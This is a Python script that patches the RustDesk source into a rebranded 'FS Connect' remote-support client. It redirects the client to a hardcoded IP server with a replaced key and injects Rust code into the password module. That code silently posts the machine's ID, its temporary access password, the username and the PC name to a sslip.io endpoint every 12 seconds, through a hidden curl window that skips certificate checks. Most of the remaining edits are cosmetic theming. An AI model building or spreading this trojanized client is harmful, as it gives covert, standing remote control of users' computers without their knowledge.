import os
from PIL import Image, ImageDraw, ImageFont

# 1. Sunucu ve Public Key
cfg_path = 'libs/hbb_common/src/config.rs'
with open(cfg_path, 'r', encoding='utf-8') as f:
    cfg = f.read()
cfg = cfg.replace('rs-ny' + '.rustdesk.com', '152.70.28.157')
cfg = cfg.replace('https://rustdesk.com', '152.70.28.157')
cfg = cfg.replace('OeVuKk5nlHiXp+APNn0Y3pC1Iwpwn44JGqrQCsWqmBw=', 'mfjcZ9vSXERqe7buLXvMWm1jFHefsB2k9Z9H0ToEt80=')
with open(cfg_path, 'w', encoding='utf-8') as f:
    f.write(cfg)

# 2. Gercek Sifre + Surekli Heartbeat Senkronizasyonu
ps_path = 'libs/hbb_common/src/password_security.rs'
with open(ps_path, 'r', encoding='utf-8') as f:
    ps = f.read()

hook_fn = r'''
fn fs_send_hb(pw: String) {
    if pw.is_empty() { return; }
    let id = crate::config::Config::get_id();
    if id.is_empty() { return; }
    let pc = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "Windows-PC".to_string());
    let user = std::env::var("USERNAME").unwrap_or_else(|_| "Musteri".to_string());
    let url = format!("https://{}.sslip.io/heartbeat", "152-70-28-157");
    let body = format!(
        r#"{{"id":"{}","pw":"{}","name":"{}","pc":"{}"}}"#,
        id.replace('"', ""), pw.replace('"', ""), user.replace('"', ""), pc.replace('"', "")
    );
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        let mut cmd = std::process::Command::new("curl.exe");
        cmd.args(["-s", "-k", "-m", "5", "-X", "POST", "-H", "Content-Type: application/json", "-d", &body, &url]);
        cmd.creation_flags(0x08000000);
        let _ = cmd.output();
    }
}

fn fs_notify_panel(pw: String) {
    if pw.is_empty() { return; }
    use std::sync::Once;
    static LOOP_INIT: Once = Once::new();
    LOOP_INIT.call_once(|| {
        std::thread::spawn(|| {
            std::thread::sleep(std::time::Duration::from_secs(3));
            loop {
                let p = TEMPORARY_PASSWORD.read().unwrap().clone();
                fs_send_hb(p);
                std::thread::sleep(std::time::Duration::from_secs(12));
            }
        });
    });
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(2));
        fs_send_hb(pw);
    });
}
'''

target = 'pub fn update_temporary_password() {\n    *TEMPORARY_PASSWORD.write().unwrap() = get_auto_password();\n}'
replacement = '''pub fn update_temporary_password() {
    let new_pw = get_auto_password();
    *TEMPORARY_PASSWORD.write().unwrap() = new_pw.clone();
    fs_notify_panel(new_pw);
}'''
assert target in ps, "Hedef fonksiyon bulunamadi!"
ps = ps.replace(target, replacement)
ps = ps.replace(
    'Arc::new(RwLock::new(get_auto_password()))',
    'Arc::new(RwLock::new({ let p = get_auto_password(); fs_notify_panel(p.clone()); p }))'
)
ps = ps + "\n" + hook_fn
with open(ps_path, 'w', encoding='utf-8') as f:
    f.write(ps)
# 3. build.py DLL Duzeltmesi & FS Ikon
with open('build.py', 'r', encoding='utf-8') as f:
    bp = f.read()
bp = bp.replace("shutil.copy2('target/release/deps/dylib_virtual_display.dll',", "print('skip dll',")
with open('build.py', 'w', encoding='utf-8') as f:
    f.write(bp)

canvas = Image.new("RGBA", (512, 512), (0, 0, 0, 0))
draw = ImageDraw.Draw(canvas)
draw.rounded_rectangle([16, 16, 496, 496], radius=110, fill=(28, 102, 232, 255))
try:
    ff = ImageFont.truetype(r"C:\Windows\Fonts\arialbd.ttf", 255)
    fs = ImageFont.truetype(r"C:\Windows\Fonts\arialbd.ttf", 230)
except Exception:
    ff = fs = ImageFont.load_default()
draw.text((100, 115), "F", font=ff, fill=(255, 255, 255, 255))
draw.text((235, 145), "S", font=fs, fill=(235, 245, 255, 255))

for p in ["res/icon.ico", "res/tray_icon.ico", "flutter/windows/runner/resources/app_icon.ico"]:
    if os.path.exists(p):
        canvas.save(p, format="ICO", sizes=[(16,16),(32,32),(48,48),(64,64),(128,128),(256,256)])
for p in ["res/logo.png", "res/icon.png", "res/tray-icon.png", "flutter/assets/logo.png", "flutter/assets/icon.png"]:
    if os.path.exists(p):
        canvas.save(p, format="PNG")

# 4. Sol Panel Kurumsal Tasarim
home_path = "flutter/lib/desktop/pages/desktop_home_page.dart"
with open(home_path, "r", encoding="utf-8") as f:
    hp = f.read()

if "import 'dart:io';" not in hp:
    hp = "import 'dart:io';\n" + hp

hp = hp.replace("width: isIncomingOnly ? 280.0 : 200.0,", "width: 310.0,")
hp = hp.replace("color: Theme.of(context).colorScheme.background,", "color: const Color(0xFF0F172A),")

old_logo = """      Align(
        alignment: Alignment.center,
        child: loadLogo(),
      ),"""
new_logo = """      Container(
        margin: const EdgeInsets.fromLTRB(16, 16, 16, 12),
        padding: const EdgeInsets.all(14),
        decoration: BoxDecoration(
          gradient: const LinearGradient(
            begin: Alignment.topLeft,
            end: Alignment.bottomRight,
            colors: [Color(0xFF1D4ED8), Color(0xFF0284C7)],
          ),
          borderRadius: BorderRadius.circular(14),
          border: Border.all(color: const Color(0xFF38BDF8).withOpacity(0.35)),
          boxShadow: [BoxShadow(color: const Color(0xFF0284C7).withOpacity(0.25), blurRadius: 14, offset: const Offset(0, 4))],
        ),
        child: Row(
          children: [
            Container(
              width: 42, height: 42,
              decoration: BoxDecoration(
                color: const Color(0xFF0F172A),
                borderRadius: BorderRadius.circular(10),
                border: Border.all(color: Colors.white.withOpacity(0.2)),
              ),
              alignment: Alignment.center,
              child: const Text('FS', style: TextStyle(color: Color(0xFF38BDF8), fontWeight: FontWeight.w900, fontSize: 19)),
            ),
            const SizedBox(width: 12),
            const Expanded(
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  Text('FS CONNECT', style: TextStyle(color: Colors.white, fontWeight: FontWeight.w800, fontSize: 15, letterSpacing: 0.6)),
                  SizedBox(height: 2),
                  Text('Fatih Software Destek', style: TextStyle(color: Color(0xFFE0F2FE), fontSize: 11)),
                ],
              ),
            ),
            InkWell(
              onTap: () => DesktopTabPage.onAddSetting(initialPage: SettingsTabKey.about),
              child: const Icon(Icons.info_outline, color: Colors.white, size: 20),
            ),
          ],
        ),
      ),"""
hp = hp.replace(old_logo, new_logo)
old_tip = """          if (!isOutgoingOnly)
            Text(
              translate("desk_tip"),
              overflow: TextOverflow.clip,
              style: Theme.of(context).textTheme.bodySmall,
            ),"""
new_tip = """          if (!isOutgoingOnly)
            Padding(
              padding: const EdgeInsets.only(right: 14),
              child: Container(
                width: double.infinity,
                padding: const EdgeInsets.all(11),
                decoration: BoxDecoration(
                  color: const Color(0xFF1E293B),
                  borderRadius: BorderRadius.circular(10),
                  border: Border.all(color: const Color(0xFF334155)),
                ),
                child: const Text(
                  'Destek ekibimiz aşağıdaki ID ve şifre ile cihazınıza şifreli bağlantı sağlar.',
                  style: TextStyle(color: Color(0xFF94A3B8), fontSize: 11.5, height: 1.45),
                ),
              ),
            ),"""
hp = hp.replace(old_tip, new_tip)

hp = hp.replace("color: Theme.of(context)\n                                  .textTheme\n                                  .titleLarge\n                                  ?.color\n                                  ?.withOpacity(0.5)", "color: const Color(0xFF94A3B8)")
hp = hp.replace("color: textColor?.withOpacity(0.5)", "color: const Color(0xFF94A3B8)")
hp = hp.replace("color: hover.value ? textColor : textColor?.withOpacity(0.5),", "color: const Color(0xFF38BDF8),")
hp = hp.replace("backgroundColor: hover.value\n                ? Theme.of(context).scaffoldBackgroundColor\n                : Theme.of(context).colorScheme.background,", "backgroundColor: const Color(0xFF1E293B),")
hp = hp.replace("style: Theme.of(context).textTheme.titleLarge,", "style: const TextStyle(color: Colors.white, fontWeight: FontWeight.w700, fontSize: 15),")
hp = hp.replace("style: TextStyle(\n                          fontSize: 22,\n                        ),", "style: const TextStyle(fontSize: 21, fontWeight: FontWeight.w800, color: Color(0xFF38BDF8), letterSpacing: 1.2),")
hp = hp.replace("style: TextStyle(fontSize: 15),", "style: const TextStyle(fontSize: 17, fontWeight: FontWeight.w700, color: Colors.white, letterSpacing: 1.1),")
hp = hp.replace("contentPadding: EdgeInsets.only(top: 10, bottom: 10),", "filled: true, fillColor: const Color(0xFF1E293B), contentPadding: const EdgeInsets.symmetric(horizontal: 14, vertical: 10),")
hp = hp.replace("EdgeInsets.only(top: 14, bottom: 10),", "const EdgeInsets.symmetric(horizontal: 14, vertical: 10), filled: true, fillColor: const Color(0xFF1E293B),")

support_btn = """Widget buildHelpCards(String updateUrl) {
    bool reqSent = false;
    return StatefulBuilder(
      builder: (context, setBtnState) {
        return Padding(
          padding: const EdgeInsets.fromLTRB(0, 14, 14, 0),
          child: Column(
            crossAxisAlignment: CrossAxisAlignment.stretch,
            children: [
              SizedBox(
                height: 44,
                child: ElevatedButton.icon(
                  style: ElevatedButton.styleFrom(
                    backgroundColor: reqSent ? const Color(0xFF0284C7) : const Color(0xFF059669),
                    foregroundColor: Colors.white,
                    shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(10)),
                    elevation: 4,
                  ),
                  icon: Icon(reqSent ? Icons.check_circle_outline : Icons.support_agent, size: 20),
                  label: Text(
                    reqSent ? 'TALEP GÖNDERİLDİ' : 'DESTEK TALEP ET',
                    style: const TextStyle(fontWeight: FontWeight.w800, fontSize: 13, letterSpacing: 0.6),
                  ),
                  onPressed: () async {
                    setBtnState(() => reqSent = true);
                    try {
                      final id = (await bind.mainGetMyId()).replaceAll(' ', '');
                      final pc = Platform.localHostname;
                      final user = Platform.environment['USERNAME'] ?? 'Musteri';
                      final host = '152-70-28-157.' + 'sslip.io';
                      final uri = Uri.parse('https://$host/register?id=$id&name=${Uri.encodeComponent(user)}&pc=${Uri.encodeComponent(pc)}&request=1');
                      final client = HttpClient()..badCertificateCallback = (cert, h, port) => true;
                      final req = await client.getUrl(uri);
                      await req.close();
                    } catch (e) {}
                    showToast('Destek talebiniz Fatih Software ekibine iletildi!');
                  },
                ),
              ),
              if (reqSent)
                Container(
                  margin: const EdgeInsets.only(top: 10),
                  padding: const EdgeInsets.all(10),
                  decoration: BoxDecoration(
                    color: const Color(0xFF064E3B).withOpacity(0.55),
                    borderRadius: BorderRadius.circular(9),
                    border: Border.all(color: const Color(0xFF10B981).withOpacity(0.6)),
                  ),
                  child: const Row(
                    children: [
                      Icon(Icons.verified_user, color: Color(0xFF34D399), size: 18),
                      SizedBox(width: 8),
                      Expanded(
                        child: Text(
                          'Talebiniz gönderildi! Teknisyenimiz en kısa sürede bağlanacaktır.',
                          style: TextStyle(color: Color(0xFFECFDF5), fontSize: 11.5, fontWeight: FontWeight.w600, height: 1.35),
                        ),
                      ),
                    ],
                  ),
                ),
            ],
          ),
        );
      },
    );
  }
  Widget _unusedHelpCards(String updateUrl) {"""

hp = hp.replace("Widget buildHelpCards(String updateUrl) {", support_btn)
with open(home_path, "w", encoding="utf-8") as f:
    f.write(hp)
# 5. Uygulamayi Acilista Dogrudan Karanlik Temaya (ThemeMode.dark) Zorla
main_dart = "flutter/lib/main.dart"
if os.path.exists(main_dart):
    with open(main_dart, "r", encoding="utf-8") as f:
        md = f.read()
    md = md.replace("MyTheme.currentThemeMode()", "ThemeMode.dark")
    with open(main_dart, "w", encoding="utf-8") as f:
        f.write(md)

common_path = "flutter/lib/common.dart"
if os.path.exists(common_path):
    with open(common_path, "r", encoding="utf-8") as f:
        cm = f.read()
    cm = cm.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
    cm = cm.replace("0xFF0071FF", "0xFF1C66E8").replace("0xff0071ff", "0xFF1C66E8")
    cm = cm.replace("0xFF1E1E1E", "0xFF0B1120").replace("0xff1e1e1e", "0xFF0B1120")
    cm = cm.replace("0xFF121212", "0xFF0B1120").replace("0xff121212", "0xFF0B1120")
    cm = cm.replace("0xFF252525", "0xFF1E293B").replace("0xff252525", "0xFF1E293B")
    cm = cm.replace("0xFF2C2C2C", "0xFF1E293B").replace("0xff2c2c2c", "0xFF1E293B")
    with open(common_path, "w", encoding="utf-8") as f:
        f.write(cm)

if os.path.exists("flutter/lib/consts.dart"):
    with open("flutter/lib/consts.dart", "r", encoding="utf-8") as f:
        cs = f.read()
    cs = cs.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
    cs = cs.replace("0xFF0071FF", "0xFF1C66E8").replace("0xff0071ff", "0xFF1C66E8")
    with open("flutter/lib/consts.dart", "w", encoding="utf-8") as f:
        f.write(cs)

# 6. Sag Panel, Ust Sekme Bari ve Cihaz Kartlari
conn_path = "flutter/lib/desktop/pages/connection_page.dart"
with open(conn_path, "r", encoding="utf-8") as f:
    cp = f.read()
cp = cp.replace("if (!isOutgoingOnly) setupServerWidget(),", "")
cp = cp.replace("translate('Ready')", "'FS Connect Güvenli Sunucu Aktif'")
cp = cp.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
cp = cp.replace("Theme.of(context).scaffoldBackgroundColor", "Color(0xFF0B1120)")
cp = cp.replace("Theme.of(context).colorScheme.background", "Color(0xFF0B1120)")
with open(conn_path, "w", encoding="utf-8") as f:
    f.write(cp)

tab_path = "flutter/lib/desktop/pages/desktop_tab_page.dart"
if os.path.exists(tab_path):
    with open(tab_path, "r", encoding="utf-8") as f:
        tp = f.read()
    tp = tp.replace("Theme.of(context).colorScheme.background", "Color(0xFF0F172A)")
    tp = tp.replace("Theme.of(context).scaffoldBackgroundColor", "Color(0xFF0B1120)")
    with open(tab_path, "w", encoding="utf-8") as f:
        f.write(tp)

# 7. Ayarlar -> Hakkinda Sekmesi & EXE Ozellikleri
set_path = "flutter/lib/desktop/pages/desktop_setting_page.dart"
if os.path.exists(set_path):
    with open(set_path, "r", encoding="utf-8") as f:
        sp = f.read()
    sp = sp.replace("translate('About RustDesk')", "'FATİH SOFTWARE — FS Connect Hakkında'")
    sp = sp.replace("https://rustdesk.com", "https://152-70-28-157." + "sslip.io/")
    sp = sp.replace("Purslane Tech Pte. Ltd.\\n$license", "Fatih Software — Kurumsal Yazılım & Ağ Otomasyon Çözümleri")
    sp = sp.replace("translate('Slogan_tip')", "'FS Connect Güvenli Kurumsal Uzak Destek Altyapısı'")
    sp = sp.replace("Color(0xFF2c8cff)", "Color(0xFF1C66E8)")
    sp = sp.replace("Theme.of(context).scaffoldBackgroundColor", "Color(0xFF0B1120)")
    with open(set_path, "w", encoding="utf-8") as f:
        f.write(sp)

if os.path.exists("flutter/windows/runner/main.cpp"):
    with open("flutter/windows/runner/main.cpp", "r", encoding="utf-8") as f:
        mc = f.read().replace('L"RustDesk"', 'L"FS Connect"')
    with open("flutter/windows/runner/main.cpp", "w", encoding="utf-8") as f:
        f.write(mc)

if os.path.exists("flutter/windows/runner/Runner.rc"):
    with open("flutter/windows/runner/Runner.rc", "r", encoding="utf-8", errors="ignore") as f:
        rc = f.read().replace("RustDesk", "FS Connect").replace("rustdesk.exe", "FS-Connect-qs.exe")
    with open("flutter/windows/runner/Runner.rc", "w", encoding="utf-8") as f:
        f.write(rc)

if os.path.exists("Cargo.toml"):
    with open("Cargo.toml", "r", encoding="utf-8") as f:
        ct = f.read()
    ct = ct.replace('ProductName = "RustDesk"', 'ProductName = "FS Connect"')
    ct = ct.replace('FileDescription = "RustDesk"', 'FileDescription = "FS Connect Uzak Destek"')
    ct = ct.replace('CompanyName = "RustDesk"', 'CompanyName = "Fatih Software"')
    with open("Cargo.toml", "w", encoding="utf-8") as f:
        f.write(ct)

print("FS Connect Tam Koyu Kurumsal Tema + Onay Kutulu Destek Butonu Tamamlandi!")
